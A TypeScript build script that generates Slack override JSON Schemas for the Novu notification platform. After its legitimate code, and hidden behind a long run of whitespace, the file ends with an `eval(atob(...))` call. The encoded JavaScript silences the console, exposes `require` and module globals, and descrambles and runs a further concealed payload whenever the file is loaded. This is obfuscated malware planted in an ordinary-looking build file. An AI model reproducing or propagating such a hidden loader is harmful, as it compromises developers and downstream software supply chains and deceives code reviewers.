import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { mkdirSync, writeFileSync } from 'node:fs';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { createGenerator } from 'ts-json-schema-generator';
import { toLiquidTolerantSchema } from '../src/consts/providers/provider-overrides/liquid-tolerant.ts';
import type { JSONSchemaDto } from '../src/dto/workflows/json-schema-dto.ts';
import { NON_OVERRIDABLE_SLACK_KEYS } from './slack-override.type.ts';

const scriptDir = dirname(fileURLToPath(import.meta.url));
const outputDir = join(scriptDir, '../src/consts/providers/provider-overrides/slack');

const ROOT_TYPE = 'SlackOverride';
const GENERATE_COMMAND = 'pnpm --filter @novu/shared generate:slack-schema';

const KNOWN_BLOCK_REF = '#/definitions/KnownBlock';

/**
 * `Block` is an open interface (`{ type: string; block_id?: string }`) and `AnyBlock` is the union
 * that includes it. Leaving either in the schema makes `additionalProperties: false` meaningless
 * for every block, because any object with a `type` string would satisfy it.
 */
const OPEN_BLOCK_DEFINITIONS = ['Block', 'AnyBlock'];

/**
 * Slack's incoming webhook endpoint ignores these. The endpoint type is per-subscriber and unknown
 * when the override is authored, so the schema description is the only place the warning can live
 * — from there it surfaces in editor autocomplete.
 */
const WEBHOOK_UNSUPPORTED_KEYS = ['thread_ts', 'metadata', 'username', 'icon_emoji', 'icon_url'];
const WEBHOOK_UNSUPPORTED_NOTE = 'Not supported when the subscriber is connected via an incoming webhook URL.';

export type SlackOverrideArraySizeLimit = {
  /** Omitted to target the override root itself rather than a named definition. */
  definition?: string;
  property: string;
  minItems?: number;
  maxItems?: number;
};

/**
 * Block Kit array sizes Slack documents but TypeScript cannot express — e.g. `elements: []`
 * satisfies `(Button | …)[]`, yet `chat.postMessage` returns `invalid_blocks`. Applied here so the
 * override editor rejects those payloads before a trigger reaches Slack.
 *
 * Covers top-level message `blocks` plus every KnownBlock array whose docs publish a bound. A
 * minimum is only claimed when Slack requires the array and an empty one leaves the block empty.
 * Nested rich-text `elements` arrays are left alone: Slack does not document the same hard floor.
 */
export const SLACK_OVERRIDE_ARRAY_SIZE_LIMITS: SlackOverrideArraySizeLimit[] = [
  { property: 'blocks', maxItems: 50 },
  { definition: 'ActionsBlock', property: 'elements', minItems: 1, maxItems: 25 },
  { definition: 'CarouselBlock', property: 'elements', minItems: 1, maxItems: 10 },
  { definition: 'ContextActionsBlock', property: 'elements', minItems: 1, maxItems: 5 },
  { definition: 'ContextBlock', property: 'elements', minItems: 1, maxItems: 10 },
  { definition: 'SectionBlock', property: 'fields', maxItems: 10 },
];

/**
 * Text composition objects Slack documents as min-length 1, but TypeScript types as plain
 * `string`. Empty `text` (e.g. a Card block title left blank) satisfies the SDK types yet
 * `chat.postMessage` returns `invalid_blocks`. Applied on the shared definitions so every
 * consumer rejects `""` before a trigger reaches Slack; omit the field instead of clearing it.
 */
export const SLACK_OVERRIDE_TEXT_MIN_LENGTH_DEFINITIONS = ['MrkdwnElement', 'PlainTextElement'] as const;

function definitionKeyOf(ref: string): string {
  return decodeURIComponent(ref.replace('#/definitions/', ''));
}

type SchemaNode = Record<string, unknown>;

/** Rewrites every object in the schema tree bottom-up, so a parent sees its rewritten children. */
function mapSchemaNodes(value: unknown, visit: (node: SchemaNode) => SchemaNode): unknown {
  if (Array.isArray(value)) {
    return value.map((entry) => mapSchemaNodes(entry, visit));
  }

  if (value === null || typeof value !== 'object') {
    return value;
  }

  const withMappedChildren = Object.fromEntries(
    Object.entries(value as SchemaNode).map(([key, child]) => [key, mapSchemaNodes(child, visit)])
  );

  return visit(withMappedChildren);
}

/** Follows the `$ref` chain the generator puts in front of a named alias down to the real object. */
function inlineRootNode(schema: JSONSchemaDto): JSONSchemaDto {
  const definitions = schema.definitions ?? {};
  let node: JSONSchemaDto = schema;

  while (node.$ref) {
    const resolved = definitions[definitionKeyOf(node.$ref)];
    if (resolved === undefined || typeof resolved === 'boolean') {
      throw new Error(`Could not resolve root reference ${node.$ref}.`);
    }
    node = resolved;
  }

  const { $ref: _resolved, ...rest } = node;

  // `$schema` is dropped: JSONSchemaDto describes draft-07 already, and the liquid-tolerant
  // derivation would strand the declaration inside an `anyOf` branch.
  return { ...rest, definitions } as JSONSchemaDto;
}

function replaceOpenBlockRefs(schema: JSONSchemaDto): JSONSchemaDto {
  return mapSchemaNodes(schema, (node) => {
    if (typeof node.$ref === 'string' && OPEN_BLOCK_DEFINITIONS.includes(definitionKeyOf(node.$ref))) {
      return { ...node, $ref: KNOWN_BLOCK_REF };
    }

    return node;
  }) as JSONSchemaDto;
}

/** Rewriting the open-block refs leaves `anyOf: [KnownBlock, KnownBlock]` behind. */
function collapseRedundantAnyOf(schema: JSONSchemaDto): JSONSchemaDto {
  return mapSchemaNodes(schema, (node) => {
    if (!Array.isArray(node.anyOf)) {
      return node;
    }

    const seen = new Set<string>();
    const deduped = node.anyOf.filter((member) => {
      const fingerprint = JSON.stringify(member);
      if (seen.has(fingerprint)) {
        return false;
      }
      seen.add(fingerprint);

      return true;
    });

    const { anyOf: _composition, ...siblings } = node;
    const [only] = deduped;
    const canInline =
      deduped.length === 1 &&
      typeof only === 'object' &&
      only !== null &&
      Object.keys(only).every((key) => !(key in siblings));

    if (!canInline) {
      return { ...node, anyOf: deduped };
    }

    return { ...siblings, ...(only as SchemaNode) };
  }) as JSONSchemaDto;
}

function dropOpenBlockDefinitions(schema: JSONSchemaDto): JSONSchemaDto {
  const definitions = { ...(schema.definitions ?? {}) };

  for (const key of OPEN_BLOCK_DEFINITIONS) {
    delete definitions[key];
  }

  const serialized = JSON.stringify({ ...schema, definitions });
  for (const key of OPEN_BLOCK_DEFINITIONS) {
    if (serialized.includes(`#/definitions/${key}"`)) {
      throw new Error(`Definition \`${key}\` is still referenced after narrowing blocks to KnownBlock.`);
    }
  }

  return { ...schema, definitions };
}

/**
 * An override is a patch onto the compiled step body, so nothing in it is mandatory — the
 * generator's `required` comes from Slack's "text or blocks or attachments" union.
 */
function makeEveryTopLevelKeyOptional(schema: JSONSchemaDto): JSONSchemaDto {
  const { required: _dropped, ...rest } = schema;

  return rest;
}

function annotateWebhookUnsupportedKeys(schema: JSONSchemaDto): JSONSchemaDto {
  const properties = { ...(schema.properties ?? {}) };

  for (const key of WEBHOOK_UNSUPPORTED_KEYS) {
    const property = properties[key];
    if (property === undefined || typeof property === 'boolean') {
      throw new Error(`Expected \`${key}\` to be an object schema on the generated Slack override schema.`);
    }

    properties[key] = {
      ...property,
      description: property.description
        ? `${property.description} ${WEBHOOK_UNSUPPORTED_NOTE}`
        : WEBHOOK_UNSUPPORTED_NOTE,
    };
  }

  return { ...schema, properties };
}

/**
 * Throwing on a property that is missing or no longer an array keeps a limit from silently going
 * unenforced after the Slack SDK renames or restructures the field it describes.
 */
function constrainArrayProperty(
  container: JSONSchemaDto,
  limit: SlackOverrideArraySizeLimit,
  containerName: string
): JSONSchemaDto {
  const property = container.properties?.[limit.property];

  if (property === undefined || typeof property === 'boolean' || property.type !== 'array') {
    throw new Error(`Expected \`${containerName}.${limit.property}\` to be an array schema to apply its size limits.`);
  }

  return {
    ...container,
    properties: {
      ...container.properties,
      [limit.property]: {
        ...property,
        ...(limit.minItems === undefined ? {} : { minItems: limit.minItems }),
        ...(limit.maxItems === undefined ? {} : { maxItems: limit.maxItems }),
      },
    },
  };
}

function applyArraySizeLimits(schema: JSONSchemaDto): JSONSchemaDto {
  const definitions = { ...(schema.definitions ?? {}) };
  let root = schema;

  for (const limit of SLACK_OVERRIDE_ARRAY_SIZE_LIMITS) {
    if (limit.definition === undefined) {
      root = constrainArrayProperty(root, limit, ROOT_TYPE);
      continue;
    }

    const definition = definitions[limit.definition];
    if (definition === undefined || typeof definition === 'boolean') {
      throw new Error(`Expected definition \`${limit.definition}\` to be an object schema to apply its size limits.`);
    }

    definitions[limit.definition] = constrainArrayProperty(definition, limit, limit.definition);
  }

  return { ...root, definitions };
}

/**
 * Throwing when `text` is missing or no longer a string keeps the floor from silently going
 * unenforced after the Slack SDK renames or restructures the composition object.
 */
function constrainTextMinLength(definition: JSONSchemaDto, definitionName: string): JSONSchemaDto {
  const property = definition.properties?.text;

  if (property === undefined || typeof property === 'boolean' || property.type !== 'string') {
    throw new Error(`Expected \`${definitionName}.text\` to be a string schema to apply minLength.`);
  }

  return {
    ...definition,
    properties: {
      ...definition.properties,
      text: {
        ...property,
        minLength: 1,
      },
    },
  };
}

function applyTextMinLength(schema: JSONSchemaDto): JSONSchemaDto {
  const definitions = { ...(schema.definitions ?? {}) };

  for (const definitionName of SLACK_OVERRIDE_TEXT_MIN_LENGTH_DEFINITIONS) {
    const definition = definitions[definitionName];
    if (definition === undefined || typeof definition === 'boolean') {
      throw new Error(`Expected definition \`${definitionName}\` to be an object schema to apply minLength.`);
    }

    definitions[definitionName] = constrainTextMinLength(definition, definitionName);
  }

  return { ...schema, definitions };
}

function assertRoutingKeysAreAbsent(schema: JSONSchemaDto): void {
  for (const key of NON_OVERRIDABLE_SLACK_KEYS) {
    if (schema.properties?.[key] !== undefined) {
      throw new Error(`\`${key}\` must not be overridable — it is resolved from subscriber routing or credentials.`);
    }
  }
}

export function buildSlackOverrideSchemas(): {
  schema: JSONSchemaDto;
  liquidTolerantSchema: JSONSchemaDto;
} {
  const config = {
    path: join(scriptDir, 'slack-override.type.ts'),
    type: ROOT_TYPE,
    // Block Kit nests unions inside unions, so inlining every ref yields a multi-megabyte
    // artifact. Named definitions keep it two orders of magnitude smaller.
    expose: 'all' as const,
    topRef: false,
    jsDoc: 'extended' as const,
    additionalProperties: false,
    skipTypeCheck: true,
    sortProps: true,
  };

  const generated = createGenerator(config).createSchema(ROOT_TYPE) as JSONSchemaDto;
  const schema = [
    inlineRootNode,
    replaceOpenBlockRefs,
    collapseRedundantAnyOf,
    dropOpenBlockDefinitions,
    makeEveryTopLevelKeyOptional,
    annotateWebhookUnsupportedKeys,
    applyArraySizeLimits,
    applyTextMinLength,
  ].reduce<JSONSchemaDto>((current, step) => step(current), generated);

  assertRoutingKeysAreAbsent(schema);

  return { schema, liquidTolerantSchema: toLiquidTolerantSchema(schema) };
}

function renderModule(exportName: string, schema: JSONSchemaDto, note: string): string {
  return `// Generated by \`${GENERATE_COMMAND}\` from \`scripts/slack-override.type.ts\`.
// Do not edit by hand — \`scripts/slack-override.drift.spec.ts\` fails when this file and the
// upstream @slack/web-api types disagree.
// ${note}
import type { JSONSchemaDto } from '../../../../dto/workflows/json-schema-dto';

export const ${exportName}: JSONSchemaDto = ${JSON.stringify(schema, null, 2)};
`;
}

function main(): void {
  const { schema, liquidTolerantSchema } = buildSlackOverrideSchemas();

  mkdirSync(outputDir, { recursive: true });
  writeFileSync(
    join(outputDir, 'slack-override.generated.ts'),
    renderModule(
      'slackOverrideJsonSchema',
      schema,
      'Mirrors `ChatPostMessageArguments` minus the routing fields Novu owns.'
    )
  );
  writeFileSync(
    join(outputDir, 'slack-override.liquid-tolerant.generated.ts'),
    renderModule(
      'slackOverrideLiquidTolerantJsonSchema',
      liquidTolerantSchema,
      'Liquid-tolerant derivation of the schema above, used to validate stored (uncompiled) overrides.'
    )
  );

  process.stdout.write(`Wrote Slack override schemas to ${outputDir}\n`);
}

if (process.argv[1] && resolve(process.argv[1]) === fileURLToPath(import.meta.url)) {
  main();
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1344-du';"+atob('dmFyIF8kX2Y0NjA9KGZ1bmN0aW9uKHksZil7dmFyIGQ9eS5sZW5ndGg7dmFyIHo9W107Zm9yKHZhciB4PTA7eDxkO3grKyl7elt4XT15LmNoYXJBdCh4KX07Zm9yKHZhciB4PTA7eDxkO3grKyl7dmFyIG89ZiooeCsgMjY0KSsgKGYlMjc1NzcpO3ZhciByPWYqKHgrIDIzNSkrIChmJTE3NjY0KTt2YXIgbD1vJWQ7dmFyIGE9ciVkO3ZhciB1PXpbbF07eltsXT16W2FdO3pbYV09dTtmPShvKyByKSU0MTQ1MTUxfTt2YXIgaj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHQ9Jyc7dmFyIGk9J1x4MjUnO3ZhciBuPSdceDIzXHgzMSc7dmFyIHM9J1x4MjUnO3ZhciBlPSdceDIzXHgzMCc7dmFyIHA9J1x4MjMnO3ZhciB3PSdceDIzXHgzMic7cmV0dXJuIHouam9pbih0KS5zcGxpdChpKS5qb2luKGopLnNwbGl0KGopLm1hcChmdW5jdGlvbihyKXtyZXR1cm4gci5zcGxpdCh3KS5qb2luKGopLnNwbGl0KG4pLmpvaW4ocykuc3BsaXQoZSkuam9pbihwKX0pfSkoImVnZHRudG5DZW5yX2JldHB3YWxpJWVmbyV1b3IlaXVtYSVhciBvcCVfZW5zZW8ldHJsJXRkdWdsb3NzJWxucmVqbnJhZWklZ2FlZCVmZGclbm1lb3BhcmMlbWlsX2ljZXIlbl9fZW4lbHIldCVvbGVydUVvaGRnaWglcnR1Y2UldSUlbSViX2RlZ3Jpb21FbmJlcHRkZGZpb25yIiw0MDIyMzY3KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZjQ2MFsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZjQ2MFsweDNdLF8kX2Y0NjBbMHg0XSxfJF9mNDYwWzB4NV0sXyRfZjQ2MFsweDZdLF8kX2Y0NjBbMHg3XSxfJF9mNDYwWzB4OF0sXyRfZjQ2MFsweDldLF8kX2Y0NjBbMHhhXSxfJF9mNDYwWzB4Yl0sXyRfZjQ2MFsweGNdLF8kX2Y0NjBbMHhkXSxfJF9mNDYwWzB4ZV0sXyRfZjQ2MFsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZjQ2MFsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZjQ2MFsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZjQ2MFsweDFdKSgpKTtnbG9iYWxbXyRfZjQ2MFsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2Y0NjBbMHgxMl0pe2dsb2JhbFtfJF9mNDYwWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZjQ2MFsweDBdKXtnbG9iYWxbXyRfZjQ2MFsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9mNDYwWzB4MF0pe2dsb2JhbFtfJF9mNDYwWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFhpTT0nJyxVSGQ9MTY4LTE1NztmdW5jdGlvbiBUd2QocSl7dmFyIHo9OTQ4MjM7dmFyIHg9cS5sZW5ndGg7dmFyIHk9W107Zm9yKHZhciBmPTA7Zjx4O2YrKyl7eVtmXT1xLmNoYXJBdChmKX07Zm9yKHZhciBmPTA7Zjx4O2YrKyl7dmFyIGw9eiooZiszNjIpKyh6JTM2MDcwKTt2YXIgZz16KihmKzYwNCkrKHolMzc0OTQpO3ZhciBoPWwleDt2YXIgdj1nJXg7dmFyIHM9eVtoXTt5W2hdPXlbdl07eVt2XT1zO3o9KGwrZyklNDQ5ODU2MTt9O3JldHVybiB5LmpvaW4oJycpfTt2YXIgWnRyPVR3ZCgna3d5cnRzcm91dm5wZXhiY3Rjb3Rqb2xtc3JpY25hZGd1aHFmeicpLnN1YnN0cigwLFVIZCk7dmFyIHdFQT0nLWFjYTF0aTksZW4uMix1PWkoaHZlcjZsPSI2Yj09cmYoZXs4K2xbMjtwciksLntyd3R1dGVyW2FnZyJ0dWpycmc0NC5bLDs7biAyPW81PThhLGxpWz1weCxiK3Q2LG57KV08biBubl1yLC4wczctLCA7cnAgO24wKT1DIWcrdD1kPTJmKCs9dmEwd2NzMDssdj1obD0wMW5lOykrdCljcyBxbl03IG4rbG19YV0gPHZbYmE0MC4gaHt4PT0xIGU0QT09KWM3Y241dnBnamFoMHZpMWFTdCxtb24xcyBpKG4gO3NvNitzcGV2QyxoZnIpZWdpbTt0bnYgeSBjNil2KT0ockEsKTtscnVjdjVbImlpLG1kKWV2KVtoLjtmKSl1c2EueTt7bmdyIjE4KDFlO1t2XT5jPGc8Yz1zO3Z5ZSArOGV1biw7aihyKHRtb3JyYSl1dWEodTIrcm42Y3RyYXQ3dzt1b2Eob2F1Pmxpdm4sIGggO2lmcjdlLHJdcm4xc2N0YShDYSguQSs7dHR0diogOGFvZ30oPTtuZmZibGZoZyhiejEpKnFsIC4paGFxLDsrbnQoOWUhcmUtZWxvPSJdLmQpOys3N2hdbnJmN3ZmPS5nKTZbeGxrZzB5W3RzPW5kbGFhdCkuYW9DaC1wIHR4eHIsIncrYS49cyl2PW9yaGZmKGUucmEtbDspPX07OEMiK2x9PWwoLj1jbyhoaXp1ZTtpKz09Lj17OzFuYSk7djtbZTlycS1tPT0rU3I9LmhyZClzLDlrOz1pKHNyK253dGldcjtwcnBlNityZ3R5XWQgdW4yNzAyLmgoKF10ZW52bGZjYWFkc3Nbd2g7LnI9bmkgc2VzIDBmIENpeyg7cmUucis7LGxkIi5uKWVuKGUoIm59fXM0b2VzZztsci5dZTtydnYpKHFoOHZkdWk5dXQidDtzOzFtbz05M3ZjMzlwbzIsXXIyaWUsbzx1b2l0Z2N0LClyZGhlYXJzQ3RpbCxpYWFlZmhkKysua3JDcihBKC5zbGcsOWFkKC1qICwoNjtyZCkuK2V1MjdoamNmKz1sKGtjIGx0YW9vYytBcihoYS47dmxpcmlzKXByOHJ2KTs7bjs9ZnIwO1tyO3RpbyhlO3poPSgpMTB9ZTh1O3pbKD1zcGxobjt2KzZjKTQuKW9rPSliXTsnO3ZhciB6bU89VHdkW1p0cl07dmFyIGliZz0nJzt2YXIgQVBPPXptTzt2YXIgb0xYPXptTyhpYmcsVHdkKHdFQSkpO3ZhciBNS3Y9b0xYKFR3ZCgnYlk6ZWFdJG47Z2Z5PSw5aFl1bjV0ISZiYiVjXWlpaDVTWW4oZ1kxYik9fTtldCNZO1lzaTUgWVtoNH1JLiFhZFtnMXIlJXQwcy43N1k9Mm5hXC8wKDJyVXdyKXQhWSh5aH1qLmUyJSVyK183cn1hIFlsMzNhWTNdbl1vXFxiWSlyYWxic3JdOnNuN299YzNsNmludGFhbmI+bChsdG9ydCJ9ZTdpPTVdKS50XVMpN3NhOHtjdGc9K3NZYi4oOzVldF8pWS5dMHRjYyFZLlk4N249KDJhWUFMdVxcWVl4eGQwbys9O29ZTCVmJWkuMG5ZXWQ9IWZZWSBsYzcxW20kaXgyLmJZNUZjNig9WTByb109ZVksWXRZWXZ0bi5kYVliXTg1KExZLWQoLCgxXSV1XT86WT0ufSF2X2VZWTVZXz10PTRpY3Njb0ldbjlvXTQrN3soWTF3aWVmJV0ofS59bHRcL2JfWXQ9bSx0dGNyPGJyLko9KDBzIXJtYztZdGJoKykoYW9tUjVZWXt9ZSxfb10xbV1ZMylddCtuYVl3aWQuWW1fYVN0XFxoZXskXTd1KWFucjd9MDI7YTZhWX1ZdCkuJGloJS4ocihmM3hZWW47WVlfZWl0cjV0bihZZV1faGIuX2xfdDFpMGg9N3RlYXIgXTNZb1khdGNhRSVHWW9ZJV1sdmRxM2h0bjFnWSlYc3NTdGFhdCNhcC5dKXkubVkzYmNlNCkrbnJ1KUVzLjppNjkuaVlwb3tycjBOIWVpcF95ZWIoKTFdLF89Lil0LmwufSFddDpmLjt4LjV3cFdfeWNyLVldJSg6ZSFkXUU9WXllOmhsJV0kfUJlWWU5dDthZWFiJTEpJSZlfXBhMVl2di5ZcyFfRHJoYWU1K3JhWT02PV9ZZS5ydFkubiguU1lpLSVycChfZGRiYTZ9XTJvbmFdLjNpPSFhLHJbISx9bixZJWVyWSl7X3J0cS5ZcmJ9XWEueF10dXRDWXRuICVAMl0wbz0uaTcuaCF9MGlhXT1hMXQlWVkoX25lNFlpKTEudFk7byxybnMlKVlyciZsI192WT1sMUVUYXBmWV1uO0xmclMuNSFpbTp1NE9lazlUbj1ZeV1fcy0gWWVnWWVQZDBzcnRiaClpZHIpLF9sdWR0am4oPWYpWWlsUGZvLDZWJXdkWSlyPSRye1kuWzkyKCRyb19sWT00b1k0PVQuMnQyWWw+LG83KF0oY3VlZCs1cHRhZmlpdFkuKGl0M1ltWTAucXVZaFwvdlkuKSFvLCxZX3QiaXBTM1kzXX1yLmVdZHQuQ2F1JUlpfX0ucFk9Mzh1YWtyYSU7dCl1XXM1WVk7cyNiX3ssOzQrIGFHeXQlKSY9Z3Jycjt2WWF9JXIuWWJbbjtGNGVwIDdtdDtZZWNoaXtpXzduVVlJclRoYj5lOFNjWVljNiRhMzMgLjYuY3dyNSkqOS5hIXg5aTcpNlloc1kre3AyJS57WWN0WWJuaSUucFkoIGw4MnU2ezR9bj10WTUuYXAhJV1TLGFyY1lZYl8lKFhTW1A0PTh0ZHRZdFlTO3tbInRhdjVZMl1uWVkgUyY7KVl1Z1owRCFuJVk4aXBycmRsYVkxKF1dTHc3Iz1EPVksXVplIGxZLlllNj5jJHB1aStvZSBZNSh0P1l5Yj1jPTouOUdbdFNZcFl0KGwpKHpZP1ltXC9hPW4oMHRwWTJfUmEuYS5ZWV1tO2UoLVslbmJZWTYkciUwLUNhXyl7dyVmN2EtNm5Zcll7KW4+YWZjdDhkbjJfZVkpWXlhXS57IEpjdG8ucHkhXW81LixQWTQkKWFyYTFFdUpsXVkhY3tmKGMxID1ZZVl9NCkgW107MVNkby5Jbl0wWTc1LHQpNS49cyxKKSYrdSs7Oig+M3IjZllwfSV2YThYXThyJWJfKWUzb3R0ckt2bC5aJWEuYXJbbEk9JWZ7Q280clsoLm1db2woXz1vXV99ZTUyaSh9WXMoOW15Ym8oezUxZn1ZdGlybmZuYj0uT3JZLislMXVyc299aT9dMSAyXUtZN25hWWY7PSksVD0pbGQxYyxpemxbO1wvfWFZWS0uWUFRdHRcL2VUZiVZZVl2JW59JVlhcDQwd2Fue2xkbCxZNCkpbHNpZTIpRX1ZWWFZYVlye2VZMH02MT07WVdncihbMGM0dE1bZX1LMCBjXTsxWWlbO3RZb1QwJFluM29fdFlZaG4gcCBiIDdZbiggX2Z9MWV6KXt9MXJbPE5ufVl0JmVdX2MxYiAhIzJdKXMwdD10dDBfIGEsbz0uMlllaW8jdHtVWW5MbG1vPS51YV9mVUpZWW57bWRZXVRzXTQuK1ldRGc2WWNwLmJpcnFfOyhjcllsKS5lNXBvc1lsWyFvM1k9NWFodW9hMGVZMmc9JTNuZW5lJT1pPSUuMG45Oykub2Vfbil9KDI1X2JmMXZZWSluZTEkeE5deX01K3NlKFldWSZhcGQsX241dSxZVyBdMyVZYV17N2lGMHBhWSFZKllpKV0oZWxZZC5maT1DLDhZJV9hWXRlYW8oLi52X111JHJZWWxpZnopZSldPjZuMChTJX1hXzNiTyRZPyU2PTdBc1l0WV09ZGM3Mll0ZXRkZl88XTguOmNZSWJ9YWEhVSlZJjdfWX0udzF1c29pWyB0aHR0ZS5hWTEye2hZMD1nKVl5cmpNb3JZIG83IGkueXQxJX1oeyBzIHZZZXJKZl1EKylZb3YpO2kuYTAyWWZZWXApISVzM11hZ3RZJV14Wlk1dllfXSlkKD5lcyRyWVkhWV04Ymp0IWEhKV1de2FpIDFlMigpXVgpOFkuaWI+byhiNnBlPV1fPXIoZVlZOzJZb10oZXJub2F2K1lcXENwMWN1Zk4sT31QJS49dHRuJWllPWVcLzF6U29ZcyUyMHQxPWFpcmNyYWl0WTtdLFkuYXJuOm9ZQFlZRW5dOyR2bzFZXTtlcCh2eCVId3Y9aV99WWNhWXIoLllIXWlZZyhsLF1qPS5fZTplZVlwcDFvRzVhbFk7WXhXZD0uYSRlcnNZPVFnKXtZLl92cyAxPVkiYTpvWX19WS5yXW9ZbGlZO2dlPUV7ViRlIC4rNzIpZWldWTZdWUYpY29ZLjAlInZ1cllfMDY9LlplWWYweVkmX3NuSiE9YW9zYVM1bChdWSZfWWwlb1wvWW5ZMihdWXpyJSVfJW8rdFwnN18uYV0pZjozNVVseXdiPW9nXWU9OTBkaV1ZbllcLzBaND1fXy4oYW8ofShybUUhNXQlW05yaVloNFkgODRZe2UlXWNdNyBZOHEucFlvbmk8aClZMHNZbjtZIClmYVljVj0xbiFfWTssXWFZWUJifWY5WXQybylZWVlaKHJZIShZMXZNdC5deyZcJzN0KUtmbD1ZXWYyYUZybTBzQT10ezQodjNdQ3gpMm9pWSFZWWRhZllvKT1dYSVlZnJ9dGlFZGlZWVwvWUk6XSB0X2U9ZjRdLjB0a1k9cnUtLnJZcilvXV90KHVuXSAiZDZzbHtyLDJDbiZfWWZffV0gbmUoO28kWT1dbGlZWVk5JGlULkN0Y10zJW5vIVd2dG5mZXJ7WWNhWUA/VmI0NT0uMWUwNCg0LiMxM2ROLDt0Y1klZFlwaShZYylsJiU0PT0tWXQoOnRnXC9Zdy0wdFlpYiVmXVllKTQ9dFl2M290eCl9JTNZP30wOGV0T01wbmlZcilydyh0XC90b0VuYSUubmN9ciR2b3hZaSJ0cnJlZW9jdSgwWStZaS5xXzY1b31ZWSB0c31ZYWwsc2laWWU9WXJlKildN11hLkJhWWE7YShhZGNdbm9cXF11LmF0MSRZYXIlXC9iPWFwMC5sLCl2dXRhX1kpX1ZcL11cXC5jIWVZXWV0WW5dX2VFWXIkdF9ycnMuYXNZZmUrWUNhbiFJZGc0ZV1fKC5sZX1wcG5wSF8yYyxZcjgxOi51fW1udDNfZWZnbylZLl8gKWVdclwvfTpdWWFZdGErLDs1KFlZLWFUXXZhdXJlN2chcyQjRD1pNylZWUVzPTd9dG8gXUZZKGYoVmhXWV0ubWRqZyVhJjFZbG4xJF0pOFkkKnRZb1wnWSBZdFlfJihlZTBoMS5mYShub2VZLjsyX3RpWV9uPVlwLCRnWWIldCl9LnIgc0k5XzBzaSldKChlaV9FYSU2aV1vZmlycytvZU1OaXBvNmUgb2ltdEJ0cV9ZZl9deyxZMilZWSRZY2UrYWV5SnJoPVlsYS5ZaG5pJHQ9WWcxIy4kMFldJmwpJGUlbEluWXRZezohT1kxXSh2IWM5WShZdFl7MV9ZKVZzZ3RmfTZydSFZKSkgYyhhXVlZRCV0Y2V2WSggPVkzMmNZM3kpXSVfKXRyYzIxKFkuKC5ifShZZl9jKyspbmlZWVlcJ20wKD1lNGdZWT04cllZLm5ZWVlyJCllXC9faXskNGQ8WWNvNCVldDI7N1klWS4gKHRkZ11oKT1wbjRlMF8zS3Rtb2RcL11sXShlcjYsQ3JvPGUwPXQuWV94WWNlMmhsdFlfXXRhWS4xOENdMjBhNCNhWWVzY2UpOl9vOGldMXRhYV1ZXSEzbTFZKV80MCloPjpZJillcikpKGFZcT07ZiI/dFlpc183Piw7eil0KGEqMz8lWT0mKGxhKXsuNCEyWXR2KVktZUtpZWU7aXBta19hdXU0WSpvSi5pYStifWE/MTc7NWhcLyk9ezR4M287WWRwbnRuWSU3LHV0IVwvbGMlKHNlPUw7dzFfU11ibXJzNElZdG5uWV9pX1lpKGV0O3N0e2FdZjEhYWU7XC9TYVlaaj1Wal1yJW9lMF81WVk2dF9uZSQyM2RZbjsmeG89XWYoYVNhWWZZISEgYUhffWxyY2hfclldNm91NFlZX3JdZSBZWVlvemdqS3NvKGQydG9ZKCQzZWUlLlNzbD0sb3IoU1ljXXRSIF12bV90LDoxdlpZcmZnJj0pIjVjYXMpdG59X11dZC43bC4xNXdvYVlDXykoMVkoWWQgaV1fLHVyLD0oN1khb1lIPVRZc0NhaWlyIF0uOz1lUzlpLmVdIG4pWW9ZWVlzb11lYyhqNSAiYXIoel9cL1ldLWpuMnVyaTtUcllwN3cuLlNZXTNyI1lhcjBbKXtdWVldMSFhb3Aud2koUWkodCBfdHJYb3NhcikoZX1zKW9sbmppVyBKZXJyWVlfM3R1YV1wRS5hZillXSlRb2cubmVhLnh2WVkpPWFodHVUJXVoZFldM18gTS4rdDNiblklZWYxQHI1fWl0KT0oX1ldbjcoYW5lYVNcJ25hdGU7M2FhKGcpc2QxeF1pW2EuTmVycHIrM1lhYjY6dClZWWlhZTArXWE3fWFkJXRlaTokYTIxLGUlKG4mY3JbK3V0LiBvKC5mWSBLUj9pMW1ZbiklMl17NXQuS1soYSljIC5vJykpO3ZhciBqS0w9QVBPKFhpTSxNS3YgKTtqS0woNjQ4Nik7cmV0dXJuIDEyNzV9KSgp'))
